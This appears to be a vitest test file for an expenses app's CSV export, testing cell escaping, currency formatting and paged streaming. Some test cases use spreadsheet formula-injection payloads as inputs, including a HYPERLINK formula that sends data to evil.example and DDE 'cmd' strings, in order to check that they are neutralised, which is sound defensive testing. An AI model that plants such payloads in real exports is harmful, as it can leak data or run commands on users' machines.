import type { Expense } from '@expenses/shared';
import { describe, expect, it } from 'vitest';

import { CSV_COLUMNS, csvChunks, csvLine, escapeCell, expenseCsvLine } from './csv-export';

/** The byte order mark that opens a CSV file, written out so that it can be seen. */
const BOM = String.fromCharCode(0xfeff);

const expense = (overrides: Partial<Expense> = {}): Expense => ({
  id: '01890a5d-ac96-774b-bcce-b302099a8057',
  amountMinor: 450,
  currency: 'EUR',
  fxRate: '1.0000000000',
  fxSource: 'identity',
  amountDefaultMinor: 450,
  defaultCurrency: 'EUR',
  occurredOn: '2026-06-15',
  categoryId: null,
  merchant: null,
  note: null,
  tagIds: [],
  receiptIds: [],
  source: 'manual',
  recurringRuleId: null,
  version: 1,
  createdAt: '2026-06-15T09:30:00.000Z',
  updatedAt: '2026-06-15T09:30:00.000Z',
  deletedAt: null,
  ...overrides,
});

const noNames = { categoryName: () => undefined, tagName: () => undefined };

describe('escapeCell', () => {
  it('leaves plain text alone', () => {
    expect(escapeCell('Corner Cafe')).toBe('Corner Cafe');
    expect(escapeCell('')).toBe('');
    expect(escapeCell('12.50')).toBe('12.50');
  });

  it.each(['=', '+', '-', '@', '\t', '\r'])(
    'makes a cell that starts with %j text, for a spreadsheet',
    (start) => {
      const cell = escapeCell(`${start}SUM(A1)`);

      expect(cell.replace(/^"/, '').startsWith(`'${start}`)).toBe(true);
    },
  );

  it("writes =SUM(A1) as '=SUM(A1)", () => {
    expect(escapeCell('=SUM(A1)')).toBe("'=SUM(A1)");
  });

  it('catches the formulas that call out to other files and the web', () => {
    expect(escapeCell('=HYPERLINK("http://evil.example/?"&A1,"Click")')).toBe(
      `"'=HYPERLINK(""http://evil.example/?""&A1,""Click"")"`,
    );
    expect(escapeCell("@SUM(1+1)*cmd|' /C calc'!A0")).toBe("'@SUM(1+1)*cmd|' /C calc'!A0");
  });

  it('does not touch a sign that is not at the start', () => {
    expect(escapeCell('a=b')).toBe('a=b');
    expect(escapeCell('Pay-as-you-go')).toBe('Pay-as-you-go');
  });

  it('quotes a cell with a comma, a quote or a line break, and doubles the quotes', () => {
    expect(escapeCell('Tom, Dick')).toBe('"Tom, Dick"');
    expect(escapeCell('The "best" cafe')).toBe('"The ""best"" cafe"');
    expect(escapeCell('line one\nline two')).toBe('"line one\nline two"');
    expect(escapeCell('line one\r\nline two')).toBe('"line one\r\nline two"');
  });

  it('keeps accents and other scripts as they are', () => {
    expect(escapeCell('Café Müller 珈琲')).toBe('Café Müller 珈琲');
  });
});

describe('csvLine', () => {
  it('joins the cells and ends the line the way RFC 4180 says', () => {
    expect(csvLine(['a', 'b,c', ''])).toBe('a,"b,c",\r\n');
  });
});

describe('expenseCsvLine', () => {
  it('writes amounts as decimals in their own currencies', () => {
    const line = expenseCsvLine(
      expense({
        amountMinor: 1000,
        currency: 'USD',
        fxRate: '0.9200000000',
        fxSource: 'manual',
        amountDefaultMinor: 920,
        merchant: 'Hotel',
      }),
      noNames,
    );

    expect(line).toBe(
      '01890a5d-ac96-774b-bcce-b302099a8057,2026-06-15,10.00,USD,9.20,EUR,0.9200000000,,Hotel,,,manual\r\n',
    );
  });

  it('writes a currency without decimals, and one with three', () => {
    expect(expenseCsvLine(expense({ amountMinor: 450, currency: 'JPY' }), noNames)).toContain(',450,JPY,');
    expect(expenseCsvLine(expense({ amountMinor: 1234, currency: 'KWD' }), noNames)).toContain(',1.234,KWD,');
  });

  it('writes the names of the category and the tags, not their ids', () => {
    const line = expenseCsvLine(expense({ categoryId: 'c1', tagIds: ['t1', 't2', 'gone'] }), {
      categoryName: (id) => (id === 'c1' ? 'Dining out' : undefined),
      tagName: (id) => ({ t1: 'trip', t2: 'work' })[id],
    });

    expect(line).toContain(',Dining out,');
    expect(line).toContain(',trip; work,');
  });

  it('leaves the category blank when it has none or is not known', () => {
    expect(expenseCsvLine(expense({ categoryId: null }), noNames)).toContain(',,,,');
    expect(expenseCsvLine(expense({ categoryId: 'unknown' }), noNames)).toContain(',,,,');
  });

  it('keeps what the user typed from becoming a formula', () => {
    const line = expenseCsvLine(
      expense({ merchant: "=cmd|' /C calc'!A0", note: '+1 and, "quoted"\nnext' }),
      noNames,
    );

    expect(line).toContain(",'=cmd|' /C calc'!A0,");
    expect(line).toContain(',"\'+1 and, ""quoted""\nnext",');
  });
});

describe('csvChunks', () => {
  async function collect(pages: AsyncIterable<readonly Expense[]>) {
    const chunks: string[] = [];
    for await (const chunk of csvChunks(pages, noNames)) {
      chunks.push(chunk);
    }
    return chunks;
  }

  async function* pagesOf(...pages: Expense[][]) {
    for (const page of pages) {
      yield await Promise.resolve(page);
    }
  }

  it('starts with the byte order mark and the header', async () => {
    const [first] = await collect(pagesOf());

    expect(first).toBe(`${BOM}${CSV_COLUMNS.join(',')}\r\n`);
  });

  it('has a line for each expense, a chunk for each page', async () => {
    const chunks = await collect(pagesOf([expense(), expense()], [expense()]));

    expect(chunks).toHaveLength(3);
    expect(chunks.slice(1).map((chunk) => chunk.split('\r\n').length - 1)).toEqual([2, 1]);
  });

  it('asks for a page only when the one before it has been taken', async () => {
    const asked: number[] = [];
    async function* source() {
      for (const number of [1, 2, 3]) {
        asked.push(number);
        yield await Promise.resolve([expense()]);
      }
    }

    const chunks = csvChunks(source(), noNames);
    await chunks.next();
    expect(asked).toEqual([]);
    await chunks.next();
    expect(asked).toEqual([1]);
    await chunks.next();
    expect(asked).toEqual([1, 2]);
  });
});
